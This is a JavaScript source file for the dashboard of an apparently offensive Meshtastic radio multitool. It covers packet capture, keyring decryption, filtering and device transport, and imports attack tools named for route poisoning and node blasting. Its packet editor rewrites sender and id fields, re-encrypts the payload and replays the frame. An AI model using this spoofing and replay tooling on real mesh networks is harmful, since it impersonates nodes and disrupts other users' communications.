// hackmesh dashboard — Meshtastic multitool.
//
// Data flow (reactivity correct by construction, not convention):
//   * Decode at ingest. Each frame is dissected (header, plain immutable) and
//     decoded; the decode result lives in TRACKED state (`dec` keyed by id), so
//     any read (rows, analyzer, filter) subscribes naturally — no version-counter
//     hacks. NodeInfo populates a tracked `nodes` registry.
//   * Filtering is ONE derived pass writing the tracked `view.list`, which the
//     list() source reads directly. Distinct value sets (`seen`) drive dropdowns
//     (SELECT DISTINCT, not counts).
//   * Sidebar is scroll-virtualized: window `view.list` by scrollTop over
//     fixed-height rows (top/bottom spacers share the same offset as the window).
//   * Key change (manual key OR keyring push/edit) bumps a keyGen token and
//     re-derives every packet; stale-key async decodes bail before writing, so
//     the sweep workflow can't stripe the sets with mixed-key results. Decode
//     tries EVERY key against EVERY message (keyring); a key matches when the
//     plaintext parses as Data with a known portnum.

import { state, el, mount, when, list, effect, scoped } from "@nemanjan00/qrp";
import { portal, dismissable, trapFocus } from "@nemanjan00/qrp/behaviors";
import { dissect } from "./src/rfwrapper.js";
import { jsonTree } from "./src/jsontree.js";
import { hexView } from "./src/hexview.js";
import { decrypt, encrypt, channelHash } from "./src/meshcrypto.js";
import { decodeData, encodeData, hiddenFields, Envelope } from "./src/meshschema.js";
import { decodeRaw } from "./src/protobuf.js";
import { http, api, openSerial, setActiveClient, parseNodeId, parseKeyB64 } from "./src/client.js";
import { nodePicker as nodeCombo } from "./src/nodepicker.js";  // searchable node-db typeahead
import nodeBlastTool from "../tools/node_blast/ui.js";
import trkillTool from "../tools/trkill/ui.js";
import chatTool from "../tools/chat/ui.js";
import covertTool from "../tools/covert/ui.js";
import ghostAckTool from "../tools/ghostack/ui.js";
import routePoisonTool from "../tools/routepoison/ui.js";
import squatTool from "../tools/squat/ui.js";

// Build git version, baked in at bundle time by build.js (esbuild define). Falls
// back to "dev" when app.js is loaded outside that pipeline.
const HM_VERSION = typeof __HM_VERSION__ !== "undefined" ? __HM_VERSION__ : "dev";

const DIR = { 1: "RX", 2: "TX" };
// Row height is rem-based in the CSS (.packet: 2.1rem) so it scales with the
// fluid root font; read the resolved px back so the virtual-window math is exact
// at any viewport/zoom. Keep the 2.1 multiplier in sync with the stylesheet.
// Cached: getComputedStyle is too costly to call per scroll frame (winFirst/
// winCount run on every scroll). Recomputed only on layout/resize via measureRowH.
let rowHpx = 16 * 2.1;
const rowH = () => rowHpx;
function measureRowH() {
  const px = (typeof document !== "undefined" && typeof getComputedStyle === "function")
    ? parseFloat(getComputedStyle(document.documentElement).fontSize)
    : 16;
  rowHpx = (px || 16) * 2.1; // matches .packet height: 2.1rem
}
const OVERSCAN = 4; // rows rendered above/below the viewport
let seq = 0;
let logSeq = 0; // monotonic id for keyed log rendering

const ui = state({
  status: "connecting",
  tab: "analyzer",
  packets: [], // oldest..newest (append); rendered newest-first
  selectedId: null,
  key: "AQ==", // channel key (base64); "AQ==" = default public channel
  region: null,
  modem: null,
  logs: [],
  filterFrom: "",
  filterChannel: "",
  filterType: "",
  filterDir: "", // "" all / "1" RX / "2" TX (matches p.direction)
  filterQ: "",
});

// WiFi config (editable form fields) + live network status, fed by the WS
// Envelope (wifi / wifi_status). Flat cells so form inputs bind to stable keys
// (reassigning a nested object would orphan the bound inputs — see qrp SHARP-EDGES).
const net = state({
  mode: 0, ap_ssid: "", ap_pass: "", sta_ssid: "", sta_pass: "",
  st_state: "", st_ssid: "", st_ip: "", ap_ip: "", gw: "", dns: "", rssi: 0,
  saved: false, err: "", scanning: false, scanDone: false, scanErr: "", scanResults: [],
});

// GPS + RTC status (fed by the WS gps_rtc Envelope) + the manual set-time form.
const gps = state({
  present: false, fix: false, lat: 0, lon: 0, sats: 0, timeValid: false,
  rtcPresent: false, epoch: 0, tz: 0,
});
const timeform = state({ dt: "", tz: -new Date().getTimezoneOffset(), status: "" });

// Live device status for the top-bar indicators (battery + TX/RX activity aren't
// in the WS stream), polled from /api/status. Flat scalars so reads are reactive.
const sys = state({ battPresent: false, soc: 0, charging: false, currentMa: 0, tteMin: 0, txAgo: -1, rxAgo: -1, gEnabled: false, gfix: false, gsats: 0, gLink: -1 });
function pollStatus() {
  if (conn.serial) return;  // USB mode: no HTTP endpoint (hosted page 404s); status rides the Envelope stream
  fetch("/api/status").then((r) => r.json()).then((s) => {
    sys.battPresent = !!(s.batt && s.batt.present);
    sys.soc = s.batt ? s.batt.soc : 0;
    sys.charging = !!(s.batt && s.batt.charging);
    sys.currentMa = s.batt ? (s.batt.current_ma || 0) : 0;
    sys.tteMin = s.batt ? (s.batt.tte_min || 0) : 0;
    sys.txAgo = s.radio ? s.radio.tx_ago_ms : -1;
    sys.rxAgo = s.radio ? s.radio.rx_ago_ms : -1;
    sys.gEnabled = !!(s.gps && s.gps.enabled);
    sys.gfix = !!(s.gps && s.gps.fix);
    sys.gsats = s.gps ? s.gps.sats : 0;
    sys.gLink = s.gps ? s.gps.rx_ago_ms : -1;  // ms since last NMEA byte (-1 = never)
  }).catch(() => {});
}

// Key + channel store (mirrors the device NVS), fed by the WS keys/channels
// envelopes; edited in Settings and pushed back via setKeys/setChannels.
const store = state({ keys: [], channels: [] });
// UI mode: Simplified (default) hides the raw channel hash + key on attack/tool
// pages — the channel dropdown is enough; Advanced re-shows them. Persisted in
// localStorage, exported so the tool modules can react to it too.
const pref = state({ advanced: (() => { try { return localStorage.getItem("hm-advanced") === "1"; } catch { return false; } })() });
function setAdvanced(on) { pref.advanced = !!on; try { localStorage.setItem("hm-advanced", on ? "1" : "0"); } catch { /* quota */ } }

// Theme — the DEVICE owns it (persists it); the dashboard follows and can flip
// it. localStorage "hm-theme" is only the no-flash boot hint (the template head
// applies it pre-render); the device's value wins once we connect. Over USB
// serial there is no theme command, so the toggle is browser-local there.
const theme = state({ name: (() => { try { const t = localStorage.getItem("hm-theme"); return (t === "light" || t === "dark") ? t : "dark"; } catch { return "dark"; } })(), err: "" });
function applyTheme(t) {
  theme.name = t;
  try { document.documentElement.dataset.theme = t; } catch { /* headless */ }
  try { localStorage.setItem("hm-theme", t); } catch { /* quota */ }
}
// Adopt the device's theme (device wins). Silent on failure — older firmware
// has no /api/theme; we keep the local hint.
function syncTheme() {
  if (conn.serial) return; // no theme command over USB serial
  api.getTheme().then((t) => {
    t = (t || "").trim();
    if (t === "light" || t === "dark") applyTheme(t);
  }).catch(() => {});
}
// Optimistic flip; on POST failure revert and say so (sysbar warn pattern).
function toggleTheme() {
  const prev = theme.name, next = prev === "dark" ? "light" : "dark";
  theme.err = "";
  applyTheme(next);
  if (conn.serial) return; // USB: browser-local only, nothing to persist on-device
  api.setTheme(next).catch((e) => {
    applyTheme(prev);
    theme.err = "theme not saved: " + ((e && e.status) || (e && e.message) || e);
    setTimeout(() => (theme.err = ""), 4000);
  });
}
// microSD capture/replay status — fed by the sd_status Envelope (WS + serial) and
// the HTTP GET; drives the microSD tab. captures = newline-joined -> array.
const sd = state({ present: false, capturing: false, replaying: false, count: 0, last: "", captures: [], err: "" });
function applySd(s) {
  if (!s) return;
  sd.present = !!s.present; sd.capturing = !!s.capturing; sd.replaying = !!s.replaying;
  sd.count = s.count || 0; sd.last = s.last || "";
  sd.captures = (s.captures || "").split("\n").filter(Boolean);
}
const b64enc = (u8) => btoa(String.fromCharCode(...u8));
const b64dec = (s) => { try { return Uint8Array.from(atob(s), (c) => c.charCodeAt(0)); } catch { return null; } };

// Packet editor/crafter: the analyzer preview edits this one working buffer
// (raw hex), and TX replays it verbatim. Header fields, the hex box, and (soon)
// the decoded payload all read/write these bytes.
const editor = state({ hex: "", status: "" });
const bytesToHex = (u8) => [...u8].map((b) => b.toString(16).padStart(2, "0")).join(" ");
const hexToBytes = (s) => {
  const h = s.replace(/[^0-9a-fA-F]/g, "");
  if (h.length === 0 || h.length % 2) return null;
  const out = new Uint8Array(h.length / 2);
  for (let i = 0; i < out.length; i++) out[i] = parseInt(h.slice(i * 2, i * 2 + 2), 16);
  return out;
};
const hx = (n, w) => (n >>> 0).toString(16).toUpperCase().padStart(w, "0");
const editorBytes = () => hexToBytes(editor.hex) || new Uint8Array(0);
// Write `len` little-endian bytes at `off`, then push back to editor.hex (the
// single source of truth — fields and hex box both derive from it).
function writeField(off, len, val) {
  const b = editorBytes();
  if (b.length < off + len) return;
  val = val >>> 0;
  for (let i = 0; i < len; i++) { b[off + i] = val & 0xff; val = Math.floor(val / 256); }
  editor.hex = bytesToHex(b);
}
function writeFlagBits(mask, shift, val) {  // flags byte @12 is bit-packed
  const b = editorBytes();
  if (b.length < 13) return;
  b[12] = (b[12] & ~mask) | ((val << shift) & mask);
  editor.hex = bytesToHex(b);
}
// id and from feed the AES nonce (id‖from), so changing them would break the
// existing ciphertext. Preserve the payload: decrypt with the OLD nonce, write
// the new 4-byte LE value, re-encrypt with the NEW nonce. (`len` is always 4;
// kept for a uniform writer signature.)
async function writeNonceField(off, len, val) {
  const b = editorBytes();
  if (b.length < 16) { writeField(off, len, val); return; }
  const d = dissect(b);
  const key = (editDec.r && editDec.r.key) || ui.key; // re-encrypt under the key the packet matched
  let plain;
  try { plain = await decrypt(d.encrypted, { id: hv(d, "id"), from: hv(d, "from") }, key); }
  catch { writeField(off, len, val); return; } // no key: can't preserve, just set bytes
  const nb = b.slice();
  let v = val >>> 0;
  for (let i = 0; i < 4; i++) { nb[off + i] = v & 0xff; v = Math.floor(v / 256); }
  const nd = dissect(nb);
  const ct = await encrypt(plain, { id: hv(nd, "id"), from: hv(nd, "from") }, key);
  const out = new Uint8Array(16 + ct.length);
  out.set(nb.slice(0, 16));
  out.set(ct, 16);
  editor.hex = bytesToHex(out);
}
const numFromHex = (s) => { const v = parseInt(String(s).replace(/^0x/i, ""), 16); return Number.isNaN(v) ? null : v; };
const numDec = (s) => { const v = parseInt(String(s), 10); return Number.isNaN(v) ? 0 : v; };

// Tracked decode results — reads subscribe, writes notify. No decodeVersion.
const dec = state({}); // id -> { mode, data?, plain?, key? }  (full decode; stored, not cached)
// Node registry — MIRRORS the device's NodeDB (fed by the WS node_db envelope),
// session-only. No localStorage, no browser-side merge: the node is the single
// source of truth, so the list can't drift or keep stale/evicted entries.
const nodes = state({}); // fromId -> { long, short }
// Explicit revision counter: qrp per-key tracking doesn't cover Object.keys()
// enumeration, so the Node-DB list subscribes to this instead (bumped on change).
const nodesMeta = state({ rev: 0 });
const bumpNodes = () => nodesMeta.rev++;
// Per-node channel memory for the attack-tool picker: the channel hash a node
// was last heard on (from the frame header — always present, even undecrypted)
// plus the key that decrypted it once we match one. Plain object, read only at
// pick time, so it needs no reactivity.
const nodeChan = {}; // fromId -> { channel: hash, key?: base64 }
function noteNodeChan(from, channel, key) {
  const nc = nodeChan[from >>> 0] || (nodeChan[from >>> 0] = {});
  if (channel != null) nc.channel = channel;
  if (key) nc.key = key;
}
const seen = state({ portnums: {}, nodes: {}, channels: {} }); // distinct value sets for dropdowns
const view = state({ list: [] }); // the filtered, newest-first view the list renders
const byId = new Map(); // id -> packet (O(1) selection)

let keyGen = 0; // bumped on key change; async decodes bail if theirs is stale

const hv = (d, name) => {
  const f = d.header.find((x) => x.name === name);
  return f ? f.value : 0;
};
const nodeIdStr = (id) => "!" + (id >>> 0).toString(16).padStart(8, "0");
const nodeLabel = (id) => {
  const n = nodes[id >>> 0];
  return n ? n.short || n.long : nodeIdStr(id);
};
const nodeName = (nid) => {
  const n = nodes[parseInt(nid.slice(1), 16) >>> 0];
  return n ? `${n.short || n.long} ${nid}` : nid;
};

// Decoded TEXT_MESSAGE_APP packets on a channel hash (oldest->newest), for the
// chat message view: the analyzer already decrypts+decodes every text packet, so
// the chat panel renders from the same stream (no separate on-device history feed).
// Called INSIDE a reactive render so its ui.packets/dec reads track for updates.
export function chatTextMessages(channelHash) {
  const chan = channelHash | 0, out = [], seen = new Set();
  for (const p of ui.packets) {
    const d = dec[p.id];
    if (d && d.mode === "schema" && d.data && d.data.portnum === "TEXT_MESSAGE_APP"
        && p.hdr && p.hdr.ok && p.hdr.channel === chan) {
      // Collapse relayed copies of the same message — same origin + mesh packet id
      // — to a single line, like the device's chat ring. The analyzer still keeps
      // every hop; only this chat view dedupes. (mid is always nonzero for real text.)
      const key = (p.hdr.from >>> 0) + ":" + (p.hdr.mid >>> 0);
      if (seen.has(key)) continue;
      seen.add(key);
      out.push({ id: p.id, from: p.hdr.from, name: nodeLabel(p.hdr.from), mine: p.direction === 2,
                 text: typeof d.data.payload === "string" ? d.data.payload : "" });
    }
  }
  return out;
}

// Ordered key candidates: the manual key first, then every stored keyring PSK
// (dedup'd). Decrypt tries EVERY key against EVERY message (wildcard/keyring,
// same rule as the device) — a packet "matches" the key whose plaintext parses
// as Data with a KNOWN portnum name (garbage CTR output won't survive that).
const keyring = () => {
  const out = [ui.key];
  for (const k of store.keys) {
    const b64 = b64enc(k.psk);
    if (!out.includes(b64)) out.push(b64);
  }
  return out;
};
const keyName = (b64) => {
  if (b64 === ui.key) return null; // the manual key — no registry name
  const k = store.keys.find((x) => b64enc(x.psk) === b64);
  return k ? k.name || "#" + k.id : null;
};
// Invalid manual key -> parseKeyB64's message ("" when ok), shown inline so a
// malformed key can't silently turn every packet into "encrypted — no matching key".
const keyErr = () => { try { parseKeyB64(ui.key); return ""; } catch (e) { return e.message; } };
// Classify a decrypted payload: schema (named Data) | raw (schema-less
// protobuf) | bare bytes.
function classify(plain) {
  try {
    return { mode: "schema", data: decodeData(plain) };
  } catch {
    try {
      return { mode: "raw", data: decodeRaw(plain) };
    } catch {
      return { mode: "bytes", plain };
    }
  }
}
const isMatch = (r) => r.mode === "schema" && typeof r.data.portnum === "string" && r.data.portnum !== "UNKNOWN_APP";

// Decode a packet against the keyring; write the full result into tracked
// `dec`, plus the distinct sets + name registry. First successful decrypt is
// kept as the fallback verdict when no key matches strictly (preserves the old
// single-key behavior for UNKNOWN_APP / schema-less traffic). `gen` guards
// against stale-key writes when the key set is swept faster than decrypts
// resolve.
async function decodePacket(p, d, keys, gen) {
  let result = null, fallback = null;
  for (const key of keys) {
    let plain;
    try {
      plain = await decrypt(d.encrypted, { id: hv(d, "id"), from: hv(d, "from") }, key);
    } catch {
      continue; // malformed key entry — skip it
    }
    if (gen !== keyGen) return;
    const r = classify(plain);
    if (!fallback) fallback = r;
    if (isMatch(r)) { result = { ...r, key }; break; }
  }
  if (!result) result = fallback || { mode: "enc" }; // "enc" = no key decrypted at all
  dec[p.id] = result;
  if (result.key) noteNodeChan(hv(d, "from"), hv(d, "channel"), result.key);  // remember the working key
  const pn = result.data && typeof result.data.portnum === "string" ? result.data.portnum : null;
  if (pn) {
    if (!seen.portnums[pn]) seen.portnums = { ...seen.portnums, [pn]: 1 };
    // NB: node names come ONLY from the device's node_db push (no browser-side
    // merge) — the device is authoritative.
  }
  const nid = nodeIdStr(hv(d, "from"));
  if (!seen.nodes[nid]) seen.nodes = { ...seen.nodes, [nid]: 1 };
}

// Decode-at-ingest runs pure-JS AES on the MAIN THREAD — the dashboard is
// served over plain HTTP from the device, so crypto.subtle (which would run
// off-thread) is unavailable (see meshcrypto.js) — and an undecryptable frame
// is tried against the WHOLE keyring. A burst (busy mesh, or the 128-frame
// backfill on WS reconnect) would hog the main thread and freeze main-thread
// rendering — most visibly the ~5fps screen mirror. So queue decodes and drain
// one per macrotask, yielding between each so paints/fetches interleave. The
// keyGen token still bails stale decodes after a key change.
const decodeQ = [];
let decodeDraining = false;
const yieldTask =
  typeof MessageChannel === "function"
    ? () => new Promise((res) => { const ch = new MessageChannel(); ch.port1.onmessage = () => res(); ch.port2.postMessage(0); })
    : () => new Promise((res) => setTimeout(res, 0));
async function drainDecodeQ() {
  decodeDraining = true;
  while (decodeQ.length) {
    const [p, d] = decodeQ.shift();
    await decodePacket(p, d, keyring(), keyGen);
    await yieldTask();  // let the mirror repaint / fetch loop run between packets
  }
  decodeDraining = false;
}
function enqueueDecode(p, d) {
  decodeQ.push([p, d]);
  if (!decodeDraining) drainDecodeQ();
}

// Batch ingest: a burst is one array reassign, not one per packet.
let inbox = [];
let flushScheduled = false;
function scheduleFlush() {
  if (flushScheduled) return;
  flushScheduled = true;
  const run = () => {
    flushScheduled = false;
    if (!inbox.length) return;
    ui.packets = ui.packets.concat(inbox);
    inbox = [];
  };
  if (typeof requestAnimationFrame === "function") requestAnimationFrame(run);
  else queueMicrotask(run);
}

const seenFrames = new Set(); // dedup key from+id+device-ts (HTTP history vs live WS)
export function addFrame(frame, meta) {
  const d = dissect(frame.payload);
  // The same physical frame can arrive twice — once in the HTTP history pull and
  // once live over the WS. Dedup by header from+id + device timestamp so the list
  // stays clean. (Imported captures skip this.)
  if (d.ok && !(meta && meta.imported)) {
    const key = (hv(d, "from") >>> 0) + ":" + (hv(d, "id") >>> 0) + ":" + (frame.timestampMs >>> 0);
    if (seenFrames.has(key)) return null;
    seenFrames.add(key);
  }
  const p = { id: ++seq, ...frame, ...(meta || {}) };
  byId.set(p.id, p);
  p.hdr = d.ok
    ? { ok: true, from: hv(d, "from"), to: hv(d, "to"), channel: hv(d, "channel"), mid: hv(d, "id") >>> 0 }
    : { ok: false };
  if (p.hdr.ok && !seen.channels[p.hdr.channel]) seen.channels = { ...seen.channels, [p.hdr.channel]: 1 };
  if (p.hdr.ok) noteNodeChan(p.hdr.from, p.hdr.channel);  // remember this node's channel
  inbox.push(p);
  if (ui.selectedId === null) ui.selectedId = p.id;
  scheduleFlush();
  if (d.ok) enqueueDecode(p, d);  // queued + yielding so RX bursts don't freeze the UI/mirror
  return p;
}

const selected = () => byId.get(ui.selectedId) || null;
const portnumOf = (p) => (dec[p.id] ? dec[p.id].data && dec[p.id].data.portnum : undefined);

export { ui };
export { pref }; // Simplified/Advanced mode — tool modules hide hash/key on it
export { nodes, nodesMeta, nodeChan }; // node registry + channel memory for tool UIs (attack pickers)
export { hx, numFromHex }; // channel-hash formatting — tool UIs show the hash as 0xNN, like the analyzer/settings
export { Envelope, NodeBlast } from "./src/meshschema.js"; // re-export for headless tests

// --- filtering: ONE derived pass -> tracked view.list (newest-first) ----------
effect(() => {
  const pkts = ui.packets;
  const from = ui.filterFrom.trim();
  const ch = ui.filterChannel.trim();
  const type = ui.filterType.trim().toLowerCase();
  const q = ui.filterQ.trim().toLowerCase();
  const wf = from ? parseInt(from.replace(/^!/, ""), 16) >>> 0 : null;
  const wc = ch !== "" ? parseInt(ch) : null;
  const wd = ui.filterDir ? parseInt(ui.filterDir) : null; // 1 RX / 2 TX / null all
  const out = [];
  for (let i = pkts.length - 1; i >= 0; i--) {
    const p = pkts[i];
    const h = p.hdr;
    if (wd !== null && (p.direction | 0) !== wd) continue;
    if (wf !== null && (!h.ok || (h.from >>> 0) !== wf)) continue;
    if (wc !== null && !Number.isNaN(wc) && (!h.ok || (h.channel | 0) !== wc)) continue;
    if (type) {
      const pn = portnumOf(p); // reads tracked dec[id] -> re-filters when decode lands
      if (!(pn || "").toLowerCase().includes(type)) continue;
    }
    if (q) {
      const s = h.ok ? (h.from >>> 0).toString(16) + " " + (h.to >>> 0).toString(16) : "";
      const nn = h.ok ? (nodes[h.from >>> 0]?.long || "").toLowerCase() : "";
      if (!s.includes(q) && !nn.includes(q)) continue;
    }
    out.push(p);
  }
  view.list = out;
});

// --- key change: bump keyGen, clear derived state, re-derive every packet ------
// Trigger = the keyring signature (manual key + stored PSKs), so a WS keyring
// push or a Settings key edit re-decodes everything just like a manual key edit.
let curSig = "";
effect(() => {
  const keys = keyring();
  const sig = keys.join(",");
  if (sig === curSig) return;
  curSig = sig;
  keyGen++;
  seen.portnums = {};
  seen.nodes = {};
  for (const id of Object.keys(dec)) delete dec[id];
  for (const id of Object.keys(nodes)) delete nodes[id];
  bumpNodes();
  // Re-decode every packet against the new keyring — queued + yielding (same as
  // ingest) so a big backlog re-decode doesn't freeze the UI/mirror. Clear any
  // pending ingest decodes first: this loop re-enqueues them all anyway, and the
  // drain reads the current keyGen so nothing decodes against a stale key set.
  decodeQ.length = 0;
  for (const p of Array.from(byId.values())) {
    const d = dissect(p.payload);
    if (d.ok) enqueueDecode(p, d);
  }
});

// --- transport ---------------------------------------------------------------
// Pull the node's RF history over reliable HTTP (TCP) — immune to the WS
// reconnect churn during page load that was silently dropping backfill. Paged:
// each page is a concatenation of [uint16 LE len][Envelope bytes] records; an
// empty page ends it. Dedup in addFrame keeps live WS frames from doubling.
async function loadHistory() {
  for (let off = 0; ; ) {
    let ab;
    try { ab = await (await fetch(`/api/history?off=${off}`)).arrayBuffer(); }
    catch { return; }
    if (!ab || !ab.byteLength) return;
    const u = new Uint8Array(ab);
    let p = 0, got = 0;
    while (p + 2 <= u.length) {
      const len = u[p] | (u[p + 1] << 8); p += 2;
      if (!len || p + len > u.length) break;
      try {
        const env = Envelope.decode(u.subarray(p, p + len));
        if (env.frame) {
          const f = env.frame;
          addFrame(
            { direction: f.direction, timestampMs: f.timestamp_ms, payload: f.payload, rssi: f.rssi, snr: f.snr, frequency: f.frequency, preset: f.preset, lat: f.lat, lon: f.lon },
            { at: f.epoch > 1600000000 ? f.epoch * 1000 : Date.now() }
          );
        }
      } catch { /* skip a corrupt record */ }
      p += len; got++;
    }
    if (!got) return;
    off += got;
  }
}

// Mirror the device's NodeDB (authoritative, no browser-side merge). Fed by the
// WS/serial node_db envelope AND the HTTP GET (web pulls it over HTTP since the
// WS push was timing-fragile on connect).
function applyNodeDb(msg) {
  if (!msg) return;
  for (const k of Object.keys(nodes)) delete nodes[k];
  (msg.nodes || []).forEach((n) => {
    nodes[n.num >>> 0] = { long: n.long_name || "", short: n.short_name || "" };
  });
  bumpNodes(); // refresh the Node-DB list
}

// The single Envelope dispatch — shared by the WiFi WebSocket and the USB serial
// transport, so both drive identical state.
function handleEnvelope(env) {
  if (env.frame) {
    const f = env.frame;
    addFrame({
      direction: f.direction,
      timestampMs: f.timestamp_ms,
      payload: f.payload,
      rssi: f.rssi, snr: f.snr, frequency: f.frequency, preset: f.preset,
      lat: f.lat, lon: f.lon, // receiver geotag at capture (0 if no fix)
      // Prefer the device's RTC capture time; fall back to browser arrival.
    }, { at: f.epoch > 1600000000 ? f.epoch * 1000 : Date.now() });
  } else if (env.config) {
    ui.region = env.config.region;
    ui.modem = env.config.modem;
  } else if (env.wifi) {
    const w = env.wifi;
    const MODENUM = { WIFI_MODE_AP: 0, WIFI_MODE_STA: 1, WIFI_MODE_APSTA: 2 };
    net.mode = typeof w.mode === "number" ? w.mode : (MODENUM[w.mode] ?? 0);
    net.ap_ssid = w.ap_ssid || ""; net.ap_pass = w.ap_pass || "";
    net.sta_ssid = w.sta_ssid || ""; net.sta_pass = w.sta_pass || "";
  } else if (env.wifi_status) {
    const s = env.wifi_status;
    const STATES = {
      0: "AP only", 1: "connecting", 2: "connected", 3: "join failed → AP",
      WIFI_STATE_AP_ONLY: "AP only", WIFI_STATE_CONNECTING: "connecting",
      WIFI_STATE_CONNECTED: "connected", WIFI_STATE_FAILED: "join failed → AP",
    };
    net.st_state = STATES[s.state] ?? String(s.state ?? "");
    net.st_ssid = s.sta_ssid || ""; net.st_ip = s.sta_ip || "";
    net.ap_ip = s.ap_ip || ""; net.gw = s.gateway || ""; net.dns = s.dns || ""; net.rssi = s.rssi || 0;
  } else if (env.keys) {
    store.keys = (env.keys.keys || []).map((k) => ({ id: k.id, name: k.name || "", psk: k.psk || new Uint8Array(0) }));
  } else if (env.channels) {
    store.channels = (env.channels.channels || []).map((c) => ({ name: c.name || "", hash: c.hash || 0, key_id: c.key_id || 0 }));
  } else if (env.sd_status) {
    applySd(env.sd_status); // live microSD status (WS + serial)
  } else if (env.node_db) {
    applyNodeDb(env.node_db); // serial transport feeds node_db here; web also pulls over HTTP
  } else if (env.gps_rtc) {
    const g = env.gps_rtc;
    gps.present = !!g.gps_present; gps.fix = !!g.gps_fix;
    gps.lat = g.lat || 0; gps.lon = g.lon || 0; gps.sats = g.sats || 0;
    gps.timeValid = !!g.gps_time_valid; gps.rtcPresent = !!g.rtc_present;
    gps.epoch = g.epoch || 0; gps.tz = g.tz_offset_min || 0;
    // Top-bar indicators: over serial there's no /api/status poll, so this
    // envelope carries battery + GPS-enabled too. (WS also gets it — harmless.)
    sys.gEnabled = !!g.gps_enabled; sys.gfix = !!g.gps_fix; sys.gsats = g.sats || 0;
    sys.battPresent = !!g.batt_present; sys.soc = g.batt_soc || 0; sys.charging = !!g.batt_charging;
    sys.currentMa = g.batt_current_ma || 0; sys.tteMin = g.batt_tte_min || 0;
  } else if (env.log) {
    const l = env.log;
    ui.logs = [...ui.logs.slice(-499), { id: ++logSeq, epoch: l.epoch || 0, ms: l.timestamp_ms || 0, lvl: typeof l.level === "number" ? l.level : 0, text: l.text || "" }];
  }
}

// Transport: WiFi (WebSocket + same-origin HTTP, the default) or USB serial.
const conn = state({ serial: false });
// Status pill color: map the free-text ui.status onto one of the link-* CSS
// classes (the raw text has spaces/colons, so it can't be a class itself).
const linkCls = () => {
  const s = ui.status;
  if (s === "connected" || s === "usb connected") return "connected";
  if (/reconnecting|dropped/.test(s)) return "reconnecting";
  if (/^connecting|opening/.test(s)) return "connecting";
  if (/^usb closed/.test(s)) return "usb"; // deliberate disconnect — neutral
  return "disconnected";
};
let wsStop = false;  // set when USB takes over, so the WS stops reconnecting

// Pull the NodeDB over HTTP (the WS push was timing-fragile). Works in both
// modes: in USB mode api.getNodeDb() returns the cached HELLO dump.
async function refreshNodeDb() { try { applyNodeDb(await api.getNodeDb()); } catch { /* offline */ } }

// USB serial: load the page from anywhere (e.g. render.com over HTTPS) and drive
// the node over the cable — no WiFi. One-way switch for the session (reload to go
// back to WiFi). Must be triggered by this click (Web Serial needs a gesture).
let serialPort = null;      // the granted SerialPort — reused to reconnect after a drop
let serialWantOpen = false; // true between connect and a deliberate disconnect
let serialReDelay = 800;    // reconnect backoff (ms), reset on a clean open

// Wire an (already-granted, open-capable) port into the app: swap the transport,
// pull state, and arm auto-reconnect. onClose distinguishes a device drop (the
// ESP32 re-enumerated on reboot/brownout → "device has been lost") from a
// deliberate disconnect: only the former retries.
async function wireSerialPort(port, first) {
  const sc = await openSerial({
    port,
    onEnvelope: handleEnvelope,
    onScreen: paintScreenFrame,
    onClose: (reason) => {
      conn.serial = false;
      if (!serialWantOpen) { ui.status = "usb closed"; return; }  // user disconnected
      ui.status = "usb dropped" + (reason && reason.message ? ": " + reason.message : "") + " — reconnecting…";
      scheduleSerialReconnect();
    },
  });
  serialPort = sc.port;
  setActiveClient(sc);
  conn.serial = true;
  serialReDelay = 800;      // clean open → reset backoff
  ui.status = "usb connected";
  pushBrowserTime();        // seed the device clock
  refreshNodeDb();          // getNodeDb() now reads the HELLO cache
}

function scheduleSerialReconnect() {
  if (!serialWantOpen) return;
  setTimeout(async () => {
    if (!serialWantOpen || conn.serial) return;
    try {
      await wireSerialPort(serialPort, false);  // reuse the granted port — no gesture needed
    } catch {
      serialReDelay = Math.min(serialReDelay * 2, 8000);  // still gone → back off, keep trying
      scheduleSerialReconnect();
    }
  }, serialReDelay);
}

async function connectSerial() {
  if (conn.serial) return;
  if (!navigator.serial) { ui.status = "no Web Serial (use Chrome/Edge/recent Firefox over HTTPS)"; return; }
  try {
    ui.status = "usb: opening…";
    wsStop = true;
    if (wsSock) { try { wsSock.close(); } catch {} }
    // Request the port once (needs this click); reconnects reuse it silently.
    const port = await navigator.serial.requestPort();
    serialWantOpen = true;
    await wireSerialPort(port, true);
    // A previously-granted device that re-appears (unplug/replug) also nudges a retry.
    navigator.serial.addEventListener("connect", (e) => {
      if (serialWantOpen && !conn.serial && (!serialPort || e.target === serialPort)) scheduleSerialReconnect();
    });
  } catch (e) {
    serialWantOpen = false;
    wsStop = false;         // user cancelled / failed → let WiFi carry on
    ui.status = "usb: " + (e && e.message ? e.message : e);
  }
}

// Exponential backoff (1s → 10s cap): a rebooting ESP32-S3 shouldn't face a 1 Hz
// reconnect storm from a constrained device. Reset on a successful open.
let reconnectDelay = 1000;
let wsReconnect = false; // first connect gets the RF backfill; reconnects skip it
let wsSock = null;
function connect() {
  if (wsStop) return;  // USB mode owns the transport
  // Match the page origin's scheme: a hosted HTTPS copy (render.com) must use
  // wss:// — a ws:// from https is mixed-content and throws. It won't reach the
  // http-only device anyway; that's expected (use the USB button there). Wrapped
  // so a failed construct can't break page load.
  const wasReconnect = wsReconnect;
  let ws;
  try {
    const scheme = (typeof location !== "undefined" && location.protocol === "https:") ? "wss" : "ws";
    ws = new WebSocket(`${scheme}://${location.host}/ws${wasReconnect ? "?reconnect=1" : ""}`);
  } catch { ui.status = "no WiFi link (use USB)"; return; }
  wsSock = ws;
  wsReconnect = true; // every later connect() (from onclose) is a reconnect
  ws.binaryType = "arraybuffer";
  ws.onopen = () => {
    ui.status = "connected";
    reconnectDelay = 1000;
    pushBrowserTime();  // seed the device clock from the browser (once per load)
    refreshNodeDb();    // NodeDB over HTTP (reliable), not the WS push
    syncTheme();        // device owns the theme — adopt its value (reconnects too)
    // Recover the frames heard during the outage (the device ignores
    // ?reconnect=1; history is an HTTP pull, dedup'd in addFrame).
    if (wasReconnect) loadHistory();
  };
  ws.onclose = () => {
    if (wsStop) return;
    ui.status = "disconnected — reconnecting…";
    setTimeout(connect, reconnectDelay);
    reconnectDelay = Math.min(reconnectDelay * 2, 10000);
  };
  ws.onmessage = (e) => {
    if (typeof e.data === "string") return; // typed Envelopes only
    try { handleEnvelope(Envelope.decode(new Uint8Array(e.data))); } catch { /* malformed: ignore */ }
  };
}
// Browser only (headless tests skip). Defer the WS until the page has finished
// loading: opening it mid-load makes it fight the gzipped bundle download for the
// ESP32's few sockets, and the device drops it (1006) until the load completes.
if (typeof location !== "undefined") {
  if (document.readyState === "complete") connect();
  else window.addEventListener("load", connect, { once: true });
